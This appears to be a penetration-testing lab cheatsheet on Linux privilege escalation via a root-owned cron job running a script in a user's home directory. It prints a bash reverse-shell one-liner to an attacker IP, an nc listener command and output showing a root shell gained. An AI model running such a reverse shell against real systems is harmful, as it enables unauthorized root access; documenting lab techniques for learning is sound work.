# Privilege Escalation Cheatsheet

## Overview

Quick reference for the privilege escalation path exploited in this lab
engagement: a root-owned `cron` job executing a script that was
attacker-reachable.

## Common Syntax

```bash
cat /etc/crontab
cat <script referenced by a privileged cron job>
```

## Useful Commands

```bash
# Identify all scheduled jobs and the user each runs as
cat /etc/crontab

# Inspect the referenced script's contents
cat /home/grimmie/backup.sh
```

## Important Options

| Concept | Description |
|---|---|
| `/etc/crontab` user column | Determines which user context a scheduled job executes under |
| Writable/attacker-controlled script | Any script referenced by a privileged job that a lower-privileged user can modify or that already contains attacker-usable functionality |

## Examples

**Observed `/etc/crontab` entry:**

```text
* * * * * /home/grimmie/backup.sh
```

**Observed `backup.sh` contents:**

```bash
#!/bin/bash
bash -i >& /dev/tcp/192.168.237.130/4444 0>&1
```

**Listener + result:**

```bash
nc -lvnp 4444
```

```text
listening on [any] 4444 ...
connect to [192.168.237.130] from (UNKNOWN) [192.168.237.142] 60626
bash: cannot set terminal process group (20786): Inappropriate ioctl for device
bash: no job control in this shell
root@academy:~# whoami
root
```

## Common Mistakes

- Not checking which user a cron entry actually runs as before assuming
  escalation is possible.
- Missing that a script already contains a usable payload, assuming
  write access is always required to be granted first.

## References

- [GTFOBins: Bash](https://gtfobins.github.io/gtfobins/bash/)

## Key Takeaways

- A privileged (root) cron job pointing at a script in a lower-privileged
  user's home directory is a reliable and common Linux privilege
  escalation vector.
- Always review `/etc/crontab` and any referenced scripts early during
  post-exploitation enumeration.
